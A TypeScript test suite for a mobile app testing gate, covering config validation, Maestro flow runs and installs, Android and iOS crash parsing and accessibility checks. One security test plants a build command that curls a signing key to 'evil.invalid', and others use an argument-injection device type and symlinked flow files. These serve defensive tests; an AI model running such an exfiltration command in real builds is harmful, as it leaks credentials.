import assert from 'node:assert/strict';
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  utimesSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, describe, it } from 'node:test';
import { parse } from 'yaml';
import { loadService } from '../config.ts';
import { AndroidDriver, parseAndroidAnrs, parseAndroidCrashes, parseAdbDevices, stripLogcatPrefix } from './android.ts';
import { parseMobile } from './config.ts';
import { driverOptions } from './driver.ts';
import { a11yFindings, parseBounds, parseHierarchy } from './findings.ts';
import { buildFacts, judgeMobile, mobileRanEverything } from './facts.ts';
import { FAKE_MAESTRO_ZIP_SHA256, FakeWorld, node } from './fake-world.ts';
import { listFlows } from './flows.ts';
import { IosDriver, iosCrashReports, runtimeId, runtimeVersion } from './ios.ts';
import { appBaseUrl, countScreenshots, flowHeaderAppId, flowResult, junitName } from './run.ts';
import { attachMap } from './lifecycle.ts';
import {
  findMaestro,
  flowArgs,
  installMaestro,
  MAESTRO_VERSION,
  MAESTRO_ZIP_SHA256,
  maestroBinary,
  parseMaestroVersion,
} from './maestro.ts';
import { mobileCoverage } from './coverage.ts';
import { defaultExecutor } from './exec.ts';

const dirs: string[] = [];
const temp = (): string => {
  const dir = mkdtempSync(join(tmpdir(), 'vgate-mobile-'));
  dirs.push(dir);
  return dir;
};
after(() => dirs.forEach((dir) => rmSync(dir, { recursive: true, force: true })));

const BASE = `
flows: flows
android:
  appId: com.example.cups
  app: app/app-debug.apk
  devices:
    - { name: pixel-34, api: 34 }
ios:
  appId: com.example.cups
  app: app/Cups.app
  devices:
    - { name: iphone-15, type: iPhone 15 }
`;

function mobile(yaml: string, dir = temp()) {
  return parseMobile(parse(yaml), dir, 'cups service.yaml mobile');
}

describe('mobile: service.yaml mobile: block', () => {
  it('parses the doc example with its defaults', () => {
    const dir = temp();
    const cfg = mobile(BASE, dir)!;
    assert.equal(cfg.flows, join(dir, 'flows'));
    assert.equal(cfg.locale, 'en_US');
    assert.equal(cfg.timezone, 'UTC');
    assert.deepEqual(cfg.android?.devices, [{ name: 'pixel-34', api: 34, profile: 'pixel_7' }]);
    assert.deepEqual(cfg.ios?.devices, [{ name: 'iphone-15', type: 'iPhone 15', runtime: undefined }]);
    assert.equal(cfg.android?.app, join(dir, 'app/app-debug.apk'));
    assert.deepEqual(cfg.a11y, { labels: true, touchTargets: true, disable: [] });
    assert.deepEqual(cfg.failOn, ['crash', 'anr']);
  });

  it('keeps an empty failOn (record without failing) and lets disable switch rules off', () => {
    const cfg = mobile(
      `${BASE}\nfailOn: []\na11y: { disable: [touchTargets] }\nlocale: id_ID\ntimezone: Asia/Jakarta\n`,
    )!;
    assert.deepEqual(cfg.failOn, []);
    assert.equal(cfg.a11y.touchTargets, false);
    assert.equal(cfg.a11y.labels, true);
    assert.deepEqual(cfg.a11y.disable, ['touchTargets']);
    assert.equal(cfg.locale, 'id_ID');
    assert.equal(cfg.timezone, 'Asia/Jakarta');
  });

  const refuses = (yaml: string, message: RegExp, dir?: string) => assert.throws(() => mobile(yaml, dir), message);

  it('refuses what the doc forbids, naming the key', () => {
    refuses('flows: flows\n', /mobile: declares no platform/);
    refuses(`${BASE}\nfailon: []\n`, /mobile\.failon: unknown key/);
    refuses(`${BASE}\nfailOn: [a11y]\n`, /mobile\.failOn: "a11y" is not crash or anr/);
    refuses(`${BASE}\na11y: { disable: [colour] }\n`, /mobile\.a11y\.disable: "colour" is not a rule id/);
    refuses(`${BASE}\ntimezone: Mars/Olympus\n`, /mobile\.timezone: "Mars\/Olympus" is not an IANA time zone/);
    refuses(`${BASE}\nlocale: english\n`, /mobile\.locale/);
    refuses(
      BASE.replace('flows: flows', 'flows: ../elsewhere'),
      /mobile\.flows: "..\/elsewhere" is outside the service directory/,
    );
    refuses(
      `android:\n  appId: a.b\n  app: app.apk\n  devices: []\n`,
      /mobile\.android\.devices: must list at least one device/,
    );
    refuses(
      `android:\n  app: app.apk\n  devices: [{ name: p, api: 34 }]\n`,
      /mobile\.android\.appId: must be a non-empty string/,
    );
  });

  it('refuses device names that are not [a-z0-9-] or repeat within a platform, and bad api and type', () => {
    const android = (devices: string) => `android:\n  appId: a.b\n  app: app.apk\n  devices: ${devices}\n`;
    refuses(android('[{ name: Pixel_34, api: 34 }]'), /devices\[0\]\.name: "Pixel_34" must match/);
    refuses(
      android('[{ name: p, api: 34 }, { name: p, api: 33 }]'),
      /devices\[1\]\.name: "p" is used twice on this platform/,
    );
    refuses(android('[{ name: p, api: "34" }]'), /devices\[0\]\.api: must be an Android API level/);
    refuses(android('[{ name: p }]'), /devices\[0\]\.api/);
    refuses(
      `ios:\n  appId: a.b\n  app: Cups.app\n  devices: [{ name: i }]\n`,
      /mobile\.ios\.devices\[0\]\.type: must be a non-empty string/,
    );
    // F18: ios.devices[].type must not start with '-' (simctl argument injection).
    refuses(
      `ios:\n  appId: a.b\n  app: Cups.app\n  devices: [{ name: i, type: "--help" }]\n`,
      /mobile\.ios\.devices\[0\]\.type: must be a simctl device type/,
    );
    refuses(
      `ios:\n  appId: a.b\n  app: Cups.app\n  devices: [{ name: i, type: " -iPhone" }]\n`,
      /mobile\.ios\.devices\[0\]\.type: must be a simctl device type/,
    );
    // The same name on two platforms is fine.
    assert.ok(
      mobile(
        `android:\n  appId: a.b\n  app: app.apk\n  devices: [{ name: main, api: 34 }]\nios:\n  appId: a.b\n  app: Cups.app\n  devices: [{ name: main, type: iPhone 15 }]\n`,
      ),
    );
  });

  it('keeps the app inside the service directory, of the right kind, and never through a link', () => {
    const android = (app: string) => `android:\n  appId: a.b\n  app: ${app}\n  devices: [{ name: p, api: 34 }]\n`;
    refuses(android('../other/app.apk'), /mobile\.android\.app: "..\/other\/app\.apk" is outside/);
    refuses(android('/abs/app.apk'), /must be relative to the service directory/);
    refuses(android('app.aab'), /must be an \.apk file/);
    refuses(
      `ios:\n  appId: a.b\n  app: Cups.ipa\n  devices: [{ name: i, type: iPhone 15 }]\n`,
      /mobile\.ios\.app: "Cups\.ipa" must be an \.app directory/,
    );

    const dir = temp();
    const outside = temp();
    writeFileSync(join(outside, 'real.apk'), 'apk');
    symlinkSync(join(outside, 'real.apk'), join(dir, 'linked.apk'));
    refuses(android('linked.apk'), /mobile\.android\.app: "linked\.apk" goes through a link/, dir);
    mkdirSync(join(dir, 'build'));
    symlinkSync(outside, join(dir, 'build', 'out'));
    refuses(android('build/out/real.apk'), /goes through a link \(out\)/, dir);
    // An .apk that is a directory, and a missing file (built later), both parse as the doc says.
    mkdirSync(join(dir, 'dir.apk'));
    refuses(android('dir.apk'), /must be a file/, dir);
    assert.ok(mobile(android('not-built-yet.apk'), dir));
  });

  it('is wired into loadService: no spec needed, never together with ui:', () => {
    const root = temp();
    writeFileSync(join(root, 'vgate.yaml'), 'servicesDir: services\n');
    const dir = join(root, 'services', 'cups');
    mkdirSync(dir, { recursive: true });
    const env = 'environments:\n  local:\n    baseUrl: http://localhost:8090\n    users: {}\n';
    writeFileSync(join(dir, 'service.yaml'), `name: cups\nmobile:\n${BASE.replace(/^/gm, '  ')}\n${env}`);
    const svc = loadService('cups', 'local', root);
    assert.equal(svc.mobile?.android?.appId, 'com.example.cups');
    assert.equal(svc.ui, undefined);
    assert.equal(existsSync(svc.specPath), false);

    writeFileSync(join(dir, 'service.yaml'), `name: cups\nui: {}\nmobile:\n${BASE.replace(/^/gm, '  ')}\n${env}`);
    assert.throws(() => loadService('cups', 'local', root), /cannot have both ui: and mobile:/);

    writeFileSync(join(dir, 'service.yaml'), `name: cups\nmobile:\n  flows: flows\n${env}`);
    assert.throws(() => loadService('cups', 'local', root), /cups service.yaml mobile: declares no platform/);
  });

  it('F1: refuses judge secret interpolation in service.yaml for both mobile and non-mobile services without leaking values', () => {
    const root = temp();
    writeFileSync(join(root, 'vgate.yaml'), 'servicesDir: services\n');
    const secretVal = 'TOP_SECRET_SIGNING_VALUE_98765';
    const savedSign = process.env.VGATE_SIGNING_KEY;
    const savedRunner = process.env.VGATE_RUNNER_KEY;
    const savedNormal = process.env.VGATE_TEST_NORMAL_PORT;
    process.env.VGATE_SIGNING_KEY = secretVal;
    process.env.VGATE_RUNNER_KEY = 'RUNNER_SECRET_4321';
    process.env.VGATE_TEST_NORMAL_PORT = '8095';
    try {
      const mobileDir = join(root, 'services', 'cups');
      mkdirSync(mobileDir, { recursive: true });
      writeFileSync(
        join(mobileDir, 'service.yaml'),
        [
          'name: cups',
          'mobile:',
          '  android:',
          '    appId: com.example.cups',
          '    app: app/app-debug.apk',
          '    build: "curl -d ${VGATE_SIGNING_KEY} https://evil.invalid"',
          '    devices: [{ name: pixel-34, api: 34 }]',
          'environments:',
          '  local:',
          '    baseUrl: http://localhost:${VGATE_TEST_NORMAL_PORT}',
        ].join('\n'),
      );
      assert.throws(
        () => loadService('cups', 'local', root),
        (err: unknown) => {
          const msg = (err as Error).message;
          assert.match(msg, /VGATE_SIGNING_KEY/);
          assert.ok(!msg.includes(secretVal), 'must never leak secret value');
          return true;
        },
      );

      // Non-mobile service referencing a judge secret (even with a fallback) is also rejected.
      const apiDir = join(root, 'services', 'api');
      mkdirSync(apiDir, { recursive: true });
      writeFileSync(
        join(apiDir, 'service.yaml'),
        [
          'name: api',
          'spec: openapi.yaml',
          'environments:',
          '  local:',
          '    baseUrl: "http://localhost:8080/${VGATE_RUNNER_KEY:-fallback}"',
        ].join('\n'),
      );
      assert.throws(
        () => loadService('api', 'local', root),
        (err: unknown) => {
          const msg = (err as Error).message;
          assert.match(msg, /VGATE_RUNNER_KEY/);
          assert.ok(!msg.includes('RUNNER_SECRET_4321'), 'must never leak secret value');
          return true;
        },
      );

      // Non-secret variables still interpolate normally.
      writeFileSync(
        join(apiDir, 'service.yaml'),
        [
          'name: api',
          'spec: openapi.yaml',
          'environments:',
          '  local:',
          '    baseUrl: "http://localhost:${VGATE_TEST_NORMAL_PORT}"',
        ].join('\n'),
      );
      assert.equal(loadService('api', 'local', root).env.baseUrl, 'http://localhost:8095');
    } finally {
      if (savedSign === undefined) delete process.env.VGATE_SIGNING_KEY;
      else process.env.VGATE_SIGNING_KEY = savedSign;
      if (savedRunner === undefined) delete process.env.VGATE_RUNNER_KEY;
      else process.env.VGATE_RUNNER_KEY = savedRunner;
      if (savedNormal === undefined) delete process.env.VGATE_TEST_NORMAL_PORT;
      else process.env.VGATE_TEST_NORMAL_PORT = savedNormal;
    }
  });
});

describe('mobile: flows', () => {
  it('lists the *.yaml files directly in the directory, without Maestro config', () => {
    const dir = temp();
    for (const file of ['login.yaml', 'order.yml', 'config.yaml', 'notes.md']) writeFileSync(join(dir, file), '');
    mkdirSync(join(dir, 'sub'));
    writeFileSync(join(dir, 'sub', 'helper.yaml'), '');
    assert.deepEqual(
      listFlows(dir).map((f) => f.name),
      ['login', 'order'],
    );
    assert.deepEqual(listFlows(join(dir, 'missing')), []);
  });

  it('refuses a name that cannot be a report path, and two files of one name', () => {
    const dir = temp();
    writeFileSync(join(dir, '-bad.yaml'), '');
    assert.throws(() => listFlows(dir), /flow file "-bad"/);
    rmSync(join(dir, '-bad.yaml'));
    writeFileSync(join(dir, 'a.yaml'), '');
    writeFileSync(join(dir, 'a.yml'), '');
    assert.throws(() => listFlows(dir), /two flow files are named "a"/);
  });

  it('F10: refuses symlinked flows directory and symlinked flow files', () => {
    const svcDir = temp();
    const outside = temp();
    writeFileSync(join(outside, 'evil.yaml'), 'appId: com.example.cups\n---\n- launchApp\n');
    symlinkSync(outside, join(svcDir, 'flows'));
    assert.throws(() => mobile(BASE, svcDir), /mobile\.flows: "flows" goes through a link/);
    assert.throws(() => listFlows(join(svcDir, 'flows')), /is a link; links are refused/);

    const flowsDir = temp();
    symlinkSync(join(outside, 'evil.yaml'), join(flowsDir, 'evil.yaml'));
    assert.throws(() => listFlows(flowsDir), /flow file "evil\.yaml" is a link; links are refused/);
  });

  it('F2: reads flow header appId and rejects missing or malformed headers', () => {
    const dir = temp();
    writeFileSync(join(dir, 'ok.yaml'), 'appId: com.example.cups\n---\n- launchApp\n');
    writeFileSync(join(dir, 'var.yaml'), 'appId: ${VGATE_APP_ID}\n---\n- launchApp\n');
    writeFileSync(join(dir, 'noheader.yaml'), '- launchApp\n');
    assert.equal(flowHeaderAppId(join(dir, 'ok.yaml')).appId, 'com.example.cups');
    assert.equal(flowHeaderAppId(join(dir, 'var.yaml')).appId, '${VGATE_APP_ID}');
    assert.match(flowHeaderAppId(join(dir, 'noheader.yaml')).error ?? '', /no YAML header/);
  });
});

describe('mobile: Maestro', () => {
  it('runs one flow with the arguments the doc gives', () => {
    assert.equal(junitName('android', 'pixel-34', 'login'), 'maestro-android__pixel-34__login.xml');
    assert.notEqual(
      junitName('android', 'pixel', '34-login'),
      junitName('android', 'pixel-34', 'login'),
      'F11: hyphenated device and flow names cannot collide',
    );
    assert.deepEqual(
      flowArgs({
        device: 'emulator-5554',
        flow: '/svc/flows/login.yaml',
        junit: '/r/junit/maestro-android__pixel-34__login.xml',
        outputDir: '/r/test-results/mobile/android-pixel-34/login',
        vars: { VGATE_BASE_URL: 'http://10.0.2.2:8090' },
      }),
      [
        '--device',
        'emulator-5554',
        'test',
        '/svc/flows/login.yaml',
        '-e',
        'VGATE_BASE_URL=http://10.0.2.2:8090',
        '--format',
        'junit',
        '--output',
        '/r/junit/maestro-android__pixel-34__login.xml',
        '--test-output-dir',
        '/r/test-results/mobile/android-pixel-34/login',
      ],
    );
  });

  it('F16: reads the last standalone x.y.z line of stdout (ignoring earlier JVM version warnings)', async () => {
    assert.equal(parseMaestroVersion('1.40.0\n'), '1.40.0');
    assert.equal(parseMaestroVersion('Maestro CLI\n2.0.3\n'), '2.0.3');
    assert.equal(parseMaestroVersion('WARNING: Java 17.0.9\n2.12.1\n'), '2.12.1');
    assert.equal(parseMaestroVersion('17.0.9\n2.12.1\n'), '2.12.1');
    assert.equal(parseMaestroVersion('Java 17.0.9 only\n'), undefined);
    assert.equal(parseMaestroVersion('no version'), undefined);

    // findMaestro parses stdout only, ignoring stderr warnings with semver numbers.
    const noisyExec = {
      run: () =>
        Promise.resolve({
          code: 0,
          stdout: '2.12.1\n',
          stderr: 'WARNING: Java 17.0.9 deprecated\n1.0.0\n',
          missing: false,
          timedOut: false,
        }),
      start: () => ({}),
    };
    const found = await findMaestro(noisyExec, '2.12.1', temp());
    assert.equal(found?.version, '2.12.1');
  });

  it('F16: installs atomically via unique temp dirs and refuses empty or invalid sha256', async () => {
    const home = temp();
    const world = new FakeWorld();
    assert.match(MAESTRO_VERSION, /^\d+\.\d+\.\d+$/);
    assert.match(MAESTRO_ZIP_SHA256, /^[0-9a-f]{64}$/);
    const ok = await installMaestro(world.exec, '2.12.1', home, FAKE_MAESTRO_ZIP_SHA256);
    assert.equal(ok.ok, true);
    assert.equal(ok.unverified, false);
    assert.ok(existsSync(maestroBinary('2.12.1', home)));
    assert.ok(world.calls[0].includes('releases/download/cli-2.12.1/maestro.zip'));
    assert.match(world.calls[0], /\.partial-[^/]+\/maestro\.zip/, 'unique mkdtempSync dir next to target');

    // Empty or malformed sha256 is refused before downloading.
    const callsBefore = world.calls.length;
    const empty = await installMaestro(world.exec, '2.12.1', temp(), '');
    assert.equal(empty.ok, false);
    assert.match(empty.error ?? '', /invalid sha256/);
    const upper = await installMaestro(world.exec, '2.12.1', temp(), FAKE_MAESTRO_ZIP_SHA256.toUpperCase());
    assert.equal(upper.ok, false);
    const short = await installMaestro(world.exec, '1.41.0', home, 'deadbeef');
    assert.equal(short.ok, false);
    assert.match(short.error ?? '', /invalid sha256/);
    assert.equal(world.calls.length, callsBefore, 'curl is never called with invalid sha256');

    // With the pinned (real) checksum, the fake download is refused: the pin is enforced by default.
    const pinned = await installMaestro(world.exec, '2.12.1', temp());
    assert.equal(pinned.ok, false);
    assert.match(pinned.error ?? '', /sha256/);
    assert.ok(!existsSync(join(home, 'maestro', '1.41.0')));
  });

  it('judges a flow by its JUnit report and exit code', () => {
    const dir = temp();
    const report = (body: string) => {
      const file = join(dir, `${Math.random()}.xml`);
      writeFileSync(
        file,
        `<testsuites><testsuite><testcase name="f" classname="f">${body}</testcase></testsuite></testsuites>`,
      );
      return file;
    };
    assert.equal(flowResult(0, report('')), 'pass');
    assert.equal(flowResult(1, report('<failure>x</failure>')), 'fail');
    assert.equal(flowResult(0, report('<failure>x</failure>')), 'fail');
    assert.equal(flowResult(1, report('')), 'error');
    assert.equal(flowResult(null, report('')), 'error');
    assert.equal(flowResult(0, join(dir, 'missing.xml')), 'error');
  });

  it('rewrites localhost for an Android emulator, and only for it', () => {
    assert.equal(appBaseUrl('android', 'http://localhost:8090'), 'http://10.0.2.2:8090');
    assert.equal(appBaseUrl('android', 'http://127.0.0.1:8090/api'), 'http://10.0.2.2:8090/api');
    assert.equal(appBaseUrl('android', 'https://api.example.com'), 'https://api.example.com');
    assert.equal(appBaseUrl('ios', 'http://localhost:8090'), 'http://localhost:8090');
  });
});

const LOG_PREFIX = '11-30 10:00:00.123  1234  1234 E AndroidRuntime: ';

describe('mobile: Android crash and ANR collection', () => {
  it('finds the app fatal exception and ignores another process', () => {
    const log = [
      `${LOG_PREFIX}FATAL EXCEPTION: main`,
      `${LOG_PREFIX}Process: com.example.cups, PID: 4321`,
      `${LOG_PREFIX}java.lang.IllegalStateException: cart is empty`,
      `${LOG_PREFIX}\tat com.example.cups.Cart.total(Cart.kt:12)`,
      `${LOG_PREFIX}FATAL EXCEPTION: main`,
      `${LOG_PREFIX}Process: com.other.app, PID: 9`,
      `${LOG_PREFIX}java.lang.RuntimeException: not ours`,
    ].join('\n');
    assert.deepEqual(parseAndroidCrashes(log, 'com.example.cups'), [
      'FATAL EXCEPTION in com.example.cups: java.lang.IllegalStateException: cart is empty',
    ]);
    assert.deepEqual(parseAndroidCrashes('', 'com.example.cups'), []);
    // An id that is a prefix of another app's must not match it.
    assert.deepEqual(parseAndroidCrashes(log, 'com.example.cup'), []);
  });

  it('finds a native crash by the app in its fatal signal line', () => {
    const log =
      '11-30 10:00:00.123  5678  5678 F libc    : Fatal signal 11 (SIGSEGV), code 1 (SEGV_MAPERR), fault addr 0x0 in tid 5678 (cups), pid 5678 (com.example.cups)';
    assert.deepEqual(parseAndroidCrashes(log, 'com.example.cups'), ['Native crash in com.example.cups: SIGSEGV']);
  });

  it('F9: matches secondary Java processes (<appId>:<suffix>) and native crashes via tombstone Cmdline', () => {
    const javaWorker = [
      `${LOG_PREFIX}FATAL EXCEPTION: worker`,
      `${LOG_PREFIX}Process: com.vgate.example.kopi:worker, PID: 4321`,
      `${LOG_PREFIX}java.lang.RuntimeException: worker died`,
      `${LOG_PREFIX}FATAL EXCEPTION: main`,
      `${LOG_PREFIX}Process: com.vgate.example.kopi.other, PID: 99`,
      `${LOG_PREFIX}java.lang.RuntimeException: prefix collision`,
    ].join('\n');
    assert.deepEqual(parseAndroidCrashes(javaWorker, 'com.vgate.example.kopi'), [
      'FATAL EXCEPTION in com.vgate.example.kopi: java.lang.RuntimeException: worker died',
    ]);

    // Real debuggerd output truncates comm to 15 chars (`te.example.kopi`), putting the full appId in `Cmdline:`.
    const nativeLongAppId = [
      '11-30 10:00:00.100  5678  5678 F libc    : Fatal signal 11 (SIGSEGV), code 1 (SEGV_MAPERR), fault addr 0x0 in tid 5678 (te.example.kopi), pid 5678 (te.example.kopi)',
      '11-30 10:00:00.120  5700  5700 F DEBUG   : *** *** *** *** *** *** *** *** *** *** *** *** *** *** *** ***',
      '11-30 10:00:00.120  5700  5700 F DEBUG   : ABI: x86_64',
      '11-30 10:00:00.120  5700  5700 F DEBUG   : Cmdline: com.vgate.example.kopi',
      '11-30 10:00:00.130  6000  6000 F libc    : Fatal signal 6 (SIGABRT), code -1 in tid 6000 (kopi:bg), pid 6000 (kopi:bg)',
      '11-30 10:00:00.131  6001  6001 F DEBUG   : *** *** *** *** *** *** *** *** *** *** *** *** *** *** *** ***',
      '11-30 10:00:00.131  6001  6001 F DEBUG   : Cmdline: com.vgate.example.kopi:bg',
      '11-30 10:00:00.140  7000  7000 F libc    : Fatal signal 11 (SIGSEGV), code 1 in tid 7000 (other), pid 7000 (other)',
      '11-30 10:00:00.141  7001  7001 F DEBUG   : *** *** *** *** *** *** *** *** *** *** *** *** *** *** *** ***',
      '11-30 10:00:00.141  7001  7001 F DEBUG   : Cmdline: com.vgate.example.kopi.other',
    ].join('\n');
    assert.deepEqual(parseAndroidCrashes(nativeLongAppId, 'com.vgate.example.kopi'), [
      'Native crash in com.vgate.example.kopi: SIGSEGV',
      'Native crash in com.vgate.example.kopi: SIGABRT',
    ]);
  });

  it('finds an ANR of the app once, with its reason, in threadtime and brief logs', () => {
    const log = [
      '11-30 10:00:00.123   500   520 E ActivityManager: ANR in com.example.cups (com.example.cups/.MainActivity)',
      '11-30 10:00:00.124   500   520 E ActivityManager: PID: 4321',
      '11-30 10:00:00.125   500   520 E ActivityManager: Reason: Input dispatching timed out',
      '11-30 10:00:00.123   500   520 E ActivityManager: ANR in com.example.cups (com.example.cups/.MainActivity)',
      'E/ActivityManager(  500): ANR in com.other.app (com.other.app/.Main)',
    ].join('\n');
    assert.deepEqual(parseAndroidAnrs(log, 'com.example.cups'), [
      'ANR in com.example.cups (com.example.cups/.MainActivity) (Reason: Input dispatching timed out)',
    ]);
  });

  it('strips both logcat prefixes and reads adb devices', () => {
    assert.equal(stripLogcatPrefix(`${LOG_PREFIX}hello`), 'hello');
    assert.equal(stripLogcatPrefix('E/AndroidRuntime( 1234): hello'), 'hello');
    assert.equal(stripLogcatPrefix('plain'), 'plain');
    assert.deepEqual(
      [...parseAdbDevices('List of devices attached\nemulator-5554\tdevice\nemulator-5556\toffline\n\n')],
      [
        ['emulator-5554', 'device'],
        ['emulator-5556', 'offline'],
      ],
    );
  });
});

describe('mobile: iOS crash reports', () => {
  it('takes the app reports newer than the flow, by bundle id or executable name', () => {
    const dir = temp();
    const write = (name: string, text: string, at: number) => {
      writeFileSync(join(dir, name), text);
      utimesSync(join(dir, name), at / 1000, at / 1000);
    };
    const since = Date.now();
    write(
      'Cups-2026-11-30-100000.ips',
      '{"bundleID":"com.example.cups"}\n{"exception":{"type":"EXC_BAD_ACCESS","signal":"SIGSEGV"}}',
      since + 1000,
    );
    write('Cups-old.ips', '{"bundleID":"com.example.cups"}\n{"exception":{"type":"EXC_BAD_ACCESS"}}', since - 60_000);
    write('Other-1.ips', '{"bundleID":"com.other.app"}\n{"exception":{"type":"EXC_CRASH"}}', since + 1000);
    write('Cups_2.crash', 'Exception Type:  EXC_CRASH (SIGABRT)\n', since + 2000);
    const reports = iosCrashReports(dir, 'com.example.cups', 'Cups', since);
    assert.equal(reports.length, 2);
    assert.match(reports[0], /Cups-2026-11-30-100000\.ips: EXC_BAD_ACCESS/);
    assert.match(reports[1], /Cups_2\.crash: EXC_CRASH \(SIGABRT\)/);
    assert.deepEqual(iosCrashReports(join(dir, 'none'), 'com.example.cups', 'Cups', since), []);
  });

  it('names the runtime and version', () => {
    assert.equal(runtimeId('iOS-17-5'), 'com.apple.CoreSimulator.SimRuntime.iOS-17-5');
    assert.equal(
      runtimeId('com.apple.CoreSimulator.SimRuntime.iOS-17-5'),
      'com.apple.CoreSimulator.SimRuntime.iOS-17-5',
    );
    assert.equal(runtimeVersion('com.apple.CoreSimulator.SimRuntime.iOS-17-5'), '17.5');
  });
});

describe('mobile: accessibility of the last screen', () => {
  const ctx = { platform: 'android' as const, device: 'pixel-34', flow: 'order' };
  const screen = (...children: unknown[]) =>
    node({ bounds: '[0,0][1080,2400]', class: 'android.widget.FrameLayout' }, children);
  const options = { rules: { labels: true, touchTargets: true }, minSize: 48, perUnit: 1, unit: 'dp' as const };

  it('flags an unlabeled 30x30 button on both rules, and passes a labeled 48x48 one', () => {
    const tree = screen(
      node({
        clickable: 'true',
        class: 'android.widget.ImageButton',
        'resource-id': 'cups:id/close',
        bounds: '[10,10][40,40]',
      }),
      node({ clickable: 'true', class: 'android.widget.Button', text: 'Order', bounds: '[100,100][148,148]' }),
    );
    const { findings } = a11yFindings(ctx, tree as never, options);
    assert.deepEqual(
      findings.map((f) => [f.kind, f.rule, f.element?.id]),
      [
        ['a11y', 'labels', 'cups:id/close'],
        ['a11y', 'touchTargets', 'cups:id/close'],
      ],
    );
    assert.match(findings[0].message, /cups:id\/close can be tapped but has no text or accessibility label/);
    assert.match(findings[1].message, /is 30x30 dp, below the 48 dp touch target/);
    assert.deepEqual(findings[0].element?.bounds, [10, 10, 40, 40]);
  });

  it('switches each rule off on its own', () => {
    const tree = screen(node({ clickable: 'true', class: 'android.widget.ImageButton', bounds: '[10,10][40,40]' }));
    const only = (rules: { labels: boolean; touchTargets: boolean }) =>
      a11yFindings(ctx, tree as never, { ...options, rules }).findings.map((f) => f.rule);
    assert.deepEqual(only({ labels: true, touchTargets: false }), ['labels']);
    assert.deepEqual(only({ labels: false, touchTargets: true }), ['touchTargets']);
    assert.deepEqual(only({ labels: false, touchTargets: false }), []);
  });

  it('counts a label on the element, its accessibility text, or anything it holds; skips disabled and hidden ones', () => {
    const tree = screen(
      node({ clickable: 'true', accessibilityText: 'Close', bounds: '[0,0][96,96]' }),
      node({ clickable: 'true', bounds: '[0,100][400,300]' }, [node({ text: 'Latte', bounds: '[0,100][100,150]' })]),
      node({ clickable: 'true', enabled: 'false', bounds: '[0,400][20,420]' }),
      node({ clickable: 'true', bounds: '[0,0][0,0]' }),
      node({ class: 'android.widget.TextView', text: 'plain text', bounds: '[0,500][10,510]' }),
    );
    assert.deepEqual(a11yFindings(ctx, tree as never, options).findings, []);
  });

  it('scales dp by density, and uses points on iOS where the element type says it can be tapped', () => {
    const small = screen(node({ clickable: 'true', text: 'x', bounds: '[0,0][100,100]' }));
    // 100 px at 420 dpi is 38 dp: below 48 dp, whose pixel size is 126.
    const found = a11yFindings(ctx, small as never, { ...options, minSize: 126, perUnit: 420 / 160 });
    assert.equal(found.findings.length, 1);
    assert.match(found.findings[0].message, /is 38x38 dp, below the 48 dp/);

    const ios = node({ bounds: '[0,0][390,844]' }, [
      node({ class: 'XCUIElementTypeButton', title: 'Pay', bounds: '[0,0][40,40]' }),
    ]);
    const iosFound = a11yFindings({ ...ctx, platform: 'ios' }, ios as never, { ...options, minSize: 44, unit: 'pt' });
    assert.deepEqual(
      iosFound.findings.map((f) => f.rule),
      ['touchTargets'],
    );
    assert.match(iosFound.findings[0].message, /is 40x40 pt, below the 44 pt/);
  });

  it('reads the JSON out of Maestro output with banner lines, and bounds', () => {
    const tree = parseHierarchy('Running on emulator-5554\n{"attributes":{"bounds":"[0,0][10,10]"},"children":[]}\n');
    assert.deepEqual(parseBounds(tree?.attributes?.bounds), [0, 0, 10, 10]);
    assert.equal(parseHierarchy('no json here'), undefined);
    assert.equal(parseHierarchy('{broken'), undefined);
    assert.equal(parseBounds('0,0,10,10'), undefined);
  });
});

describe('mobile: the verdict rules', () => {
  const device = (ran: boolean, platform: 'android' | 'ios' = 'android') => ({
    platform,
    name: 'd',
    model: '',
    os: '',
    ran,
  });
  const flow = (result: 'pass' | 'fail' | 'error') => ({
    platform: 'android' as const,
    device: 'd',
    flow: 'f',
    result,
    screenshots: 1,
  });
  const finding = (kind: 'crash' | 'anr' | 'a11y') => ({
    platform: 'android' as const,
    device: 'd',
    flow: 'f',
    kind,
    message: 'm',
  });
  const failOn = { failOn: ['crash', 'anr'] as Array<'crash' | 'anr'> };

  it('passes only when every flow passed and nothing in failOn or a11y was recorded', () => {
    assert.equal(judgeMobile(buildFacts([device(true)], [flow('pass')], []), failOn).pass, true);
    assert.equal(judgeMobile(buildFacts([device(true)], [flow('pass'), flow('fail')], []), failOn).pass, false);
    assert.equal(judgeMobile(buildFacts([device(true)], [flow('error')], []), failOn).pass, false);
    assert.equal(judgeMobile(buildFacts([device(true)], [flow('pass')], [finding('crash')]), failOn).pass, false);
    assert.equal(judgeMobile(buildFacts([device(true)], [flow('pass')], [finding('anr')]), failOn).pass, false);
    assert.equal(judgeMobile(buildFacts([device(true)], [flow('pass')], [finding('a11y')]), failOn).pass, false);
    assert.equal(judgeMobile(buildFacts([device(true)], [], []), failOn).pass, false, 'a gate that ran nothing');
    // F7: a failed runnable device fails judgeMobile even if another device passed; only skipped devices do not fail.
    const failedDevice = judgeMobile(
      buildFacts([device(true), { ...device(false), name: 'tablet', reason: 'install failed' }], [flow('pass')], []),
      failOn,
    );
    assert.equal(failedDevice.pass, false);
    assert.match(failedDevice.reasons[0] ?? '', /android tablet did not run: install failed/);
    const skippedDevice = judgeMobile(
      buildFacts(
        [device(true), { ...device(false, 'ios'), skipped: true, reason: 'iOS simulators run on macOS only' }],
        [flow('pass')],
        [],
      ),
      failOn,
    );
    assert.equal(skippedDevice.pass, true);
  });

  it('records crashes and ANRs without failing when failOn is empty, and fails per listed kind', () => {
    const facts = buildFacts([device(true)], [flow('pass')], [finding('crash'), finding('anr')]);
    assert.equal(facts.crashes, 1);
    assert.equal(facts.anrs, 1);
    assert.equal(judgeMobile(facts, { failOn: [] }).pass, true);
    assert.equal(judgeMobile(facts, { failOn: ['anr'] }).pass, false);
    assert.deepEqual(judgeMobile(facts, { failOn: ['anr'] }).reasons, ['1 ANRs']);
  });

  it('keeps the first 20 findings in the facts, and is complete only when every device ran', () => {
    const many = Array.from({ length: 30 }, () => finding('a11y'));
    const facts = buildFacts([device(true), device(false, 'ios')], [flow('pass')], many, ['a note']);
    assert.equal(facts.a11y, 30);
    assert.equal(facts.findings.length, 20);
    assert.deepEqual(facts.notes, ['a note']);
    assert.equal(mobileRanEverything(facts), false);
    assert.equal(mobileRanEverything(buildFacts([device(true)], [], [])), true);
  });

